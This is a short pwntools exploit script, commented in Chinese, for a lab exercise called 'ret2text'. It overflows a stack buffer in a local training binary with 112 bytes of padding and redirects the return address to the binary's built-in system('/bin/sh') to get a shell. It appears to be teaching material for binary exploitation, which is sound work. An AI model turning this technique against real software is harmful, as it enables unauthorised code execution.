# 实验2A - ret2text：覆盖返回地址跳转至程序内置的 system("/bin/sh") 后门
from pwn import *

# 设置目标架构和日志级别
context(arch='i386', os='linux', log_level='debug')

# 启动程序
sh = process('./ret2text')

# 目标地址：system("/bin/sh") 的入口地址
target = 0x0804863a  

# 构造 payload：112字节垃圾数据 + 目标地址
offset = 0x6c + 4
payload = b'A' * offset + p32(target)

# 发送 payload
sh.sendline(payload)

# 获得交互式 shell
sh.interactive()